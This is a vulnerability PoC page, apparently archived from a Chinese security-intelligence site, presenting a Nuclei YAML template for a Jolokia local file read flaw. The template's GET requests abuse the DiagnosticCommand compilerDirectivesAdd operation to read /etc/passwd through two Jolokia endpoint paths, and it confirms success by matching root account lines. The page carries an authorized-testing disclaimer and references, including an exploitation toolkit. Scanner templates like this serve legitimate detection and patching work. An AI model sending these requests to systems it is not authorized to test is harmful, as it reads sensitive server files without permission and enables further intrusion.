---
title: 'jolokia-file-read-compilerdirectivesadd: Jolokia - CompilerDirectivesAdd File Read'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Jolokia
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/jolokia/jolokia-file-read-compilerdirectivesadd.yaml
biupoc_url: https://poc.biu.life/ti/daEXus1lJMCqFv2s9xK710k4BreYAp17-fE3duoWb1qhNKPtr8HRbatMzGOkOxgT2LHXvyCUWjYSJMwfd8X6Y5GJ8tZquzVXHd7E_tVmc-5d1xdx4Cs
references:
- https://pentest-tools.com/vulnerabilities-exploits/jolokia-compilerdirectivesadd-file-read_26030
- https://hackerone.com/reports/2778380
- https://github.com/laluka/jolokia-exploitation-toolkit
- https://www.tenable.com/plugins/was/113200
- https://thinkloveshare.com/hacking/ssrf_to_rce_with_jolokia_and_mbeans/
- https://s4e.io/tools/jolokia-local-file-inclusion-lfi
- https://jolokia.org/
---

# jolokia-file-read-compilerdirectivesadd: Jolokia - CompilerDirectivesAdd File Read

> 数据来源：[BiuPoC](https://poc.biu.life/ti/daEXus1lJMCqFv2s9xK710k4BreYAp17-fE3duoWb1qhNKPtr8HRbatMzGOkOxgT2LHXvyCUWjYSJMwfd8X6Y5GJ8tZquzVXHd7E_tVmc-5d1xdx4Cs) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Jolokia
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Jolokia is vulnerable to local file inclusion via compilerDirectivesAdd.

## PoC

```yaml
id: jolokia-file-read-compilerdirectivesadd

info:
  name: Jolokia - CompilerDirectivesAdd File Read
  author: dhiyaneshDk
  severity: high
  description: Jolokia is vulnerable to local file inclusion via compilerDirectivesAdd.
  reference:
    - https://thinkloveshare.com/hacking/ssrf_to_rce_with_jolokia_and_mbeans/
    - https://github.com/laluka/jolokia-exploitation-toolkit
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-22,CWE-73
  metadata:
    max-request: 2
  tags: jolokia,springboot,tomcat,lfi,misconfig,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/jolokia/exec/com.sun.management:type=DiagnosticCommand/compilerDirectivesAdd/!/etc!/passwd"
      - "{{BaseURL}}/actuator/jolokia/exec/com.sun.management:type=DiagnosticCommand/compilerDirectivesAdd/!/etc!/passwd"

    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: regex
        regex:
          - "root:.*:0:0:"
          - "compilerDirectivesAdd"
        condition: and

      - type: status
        status:
          - 200
# digest: 490a004630440220438b2f1f728d61621f8bba4c31d633970a9565841f147504bb51d367e541b34b02200c4bb46f4304bca64a15501baf8b9fd12680b332607f11f70b83f8d55aadcfa0:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_jolokia-file-read-compilerdirectivesadd-jolokia-compilerdirectivesadd-file-read.yaml`](../../pocs/2025/2025_jolokia-file-read-compilerdirectivesadd-jolokia-compilerdirectivesadd-file-read.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/jolokia/jolokia-file-read-compilerdirectivesadd.yaml
- https://pentest-tools.com/vulnerabilities-exploits/jolokia-compilerdirectivesadd-file-read_26030
- https://hackerone.com/reports/2778380
- https://github.com/laluka/jolokia-exploitation-toolkit
- https://www.tenable.com/plugins/was/113200
- https://thinkloveshare.com/hacking/ssrf_to_rce_with_jolokia_and_mbeans/
- https://s4e.io/tools/jolokia-local-file-inclusion-lfi
- https://jolokia.org/
